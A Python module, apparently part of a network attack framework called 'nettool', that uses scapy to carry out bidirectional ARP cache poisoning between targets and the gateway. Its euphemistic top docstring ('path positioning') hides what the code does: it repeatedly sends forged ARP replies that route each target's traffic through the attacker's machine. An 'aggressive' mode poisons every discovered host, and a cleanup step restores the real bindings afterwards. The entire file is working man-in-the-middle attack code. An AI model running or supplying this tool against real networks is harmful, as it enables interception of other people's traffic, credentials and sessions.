"""ARP module for Layer-2 path positioning and cache maintenance."""

import threading
import time

from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp, srp

from nettool.config import OperationMode
from nettool.modules.base import BaseModule


def _resolve_mac(ip: str, iface: str) -> str:
    """Return the MAC for `ip` via a broadcast ARP request on `iface`."""
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
        timeout=2,
        iface=iface,
        verbose=0,
    )
    for _, reply in ans:
        return reply[Ether].src
    raise RuntimeError(f"No ARP reply from {ip} — check IP/interface")


class ArpModule(BaseModule):
    """Bidirectional ARP positioning between targets and the gateway.

    - `silent` mode poisons only `config.targets`; `aggressive` mode poisons all
      discovered `context.hosts`.
    - Each target is told the gateway is at our MAC, and the gateway is told the
      target is at our MAC (return path), refreshed every `config.interval_sec`.
    - `cleanup()` broadcasts the genuine IP<->MAC bindings to restore neighbors.
    """

    name = "arp"

    def setup(self) -> None:
        self.iface = self.context.interface if self.context else conf.iface
        self.attacker_mac = get_if_hwaddr(self.iface)

        self.gateway_ip = self.context.gateway_ip
        self.gateway_mac = self.context.gateway_mac or _resolve_mac(
            self.gateway_ip, self.iface
        )

        if self.config.mode is OperationMode.AGGRESSIVE:
            target_ips = [h.ip for h in self.context.hosts]
        else:
            target_ips = list(self.config.targets)
        if not target_ips:
            raise RuntimeError("ARP module has no targets (set --targets or use aggressive mode).")

        # {target_ip: target_mac}, resolved once up front.
        self.targets = {ip: _resolve_mac(ip, self.iface) for ip in target_ips}

        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._loop, daemon=True)

    def _poison_once(self) -> None:
        for ip, mac in self.targets.items():
            # tell the target: gateway is at my MAC
            sendp(
                Ether(dst=mac) / ARP(op=2, psrc=self.gateway_ip, hwsrc=self.attacker_mac,
                                     pdst=ip, hwdst=mac),
                iface=self.iface, verbose=0,
            )
            # tell the gateway: target is at my MAC (return path)
            sendp(
                Ether(dst=self.gateway_mac) / ARP(op=2, psrc=ip, hwsrc=self.attacker_mac,
                                                  pdst=self.gateway_ip, hwdst=self.gateway_mac),
                iface=self.iface, verbose=0,
            )

    def _loop(self) -> None:
        while not self._stop.is_set():
            self._poison_once()
            self._stop.wait(self.config.interval_sec)

    def start(self) -> None:
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        self._thread.join(timeout=self.config.interval_sec + 1)

    def cleanup(self) -> None:
        """Broadcast the real bindings a few times so caches recover."""
        for _ in range(3):
            for ip, mac in self.targets.items():
                sendp(
                    Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=ip, hwsrc=mac,
                                                         pdst=self.gateway_ip, hwdst=self.gateway_mac),
                    iface=self.iface, verbose=0,
                )
                sendp(
                    Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=self.gateway_ip, hwsrc=self.gateway_mac,
                                                         pdst=ip, hwdst=mac),
                    iface=self.iface, verbose=0,
                )
            time.sleep(0.2)
